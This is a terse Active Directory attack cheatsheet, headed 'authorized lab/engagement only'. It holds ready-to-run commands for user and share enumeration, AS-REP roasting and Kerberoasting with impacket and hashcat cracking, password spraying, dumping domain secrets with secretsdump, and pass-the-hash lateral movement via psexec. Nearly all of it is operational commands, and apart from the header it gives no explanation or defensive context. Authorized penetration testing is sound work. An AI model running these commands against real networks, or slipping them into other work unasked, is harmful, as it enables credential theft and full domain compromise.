# Cheatsheet — Active Directory. Authorized lab/engagement only.
```bash
export DC=10.10.10.10 ; export DOMAIN=corp.local ; export USER=jdoe ; export PASS='Pass123'
```
## Enumerate
```bash
nxc smb $DC -u $USER -p $PASS --users --groups --shares
bloodhound-python -u $USER -p $PASS -d $DOMAIN -ns $DC -c all     # feed to BloodHound
```
## AS-REP roasting (users w/o pre-auth)
```bash
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC
hashcat -m 18200 asrep.hash rockyou.txt
```
## Kerberoasting (service accounts)
```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC -request
hashcat -m 13100 spn.hash rockyou.txt
```
## Password spray (careful: lockouts)
```bash
nxc smb $DC -u users.txt -p 'Winter2025!' --continue-on-success
```
## Dump secrets (once you have admin)
```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC
```
## Pass-the-Hash lateral movement
```bash
nxc smb targets.txt -u Administrator -H <NTLM_HASH>
impacket-psexec Administrator@$TARGET -hashes :<NTLM_HASH>
```
**Next:** `hopeup sheet pivoting` / `reporting`
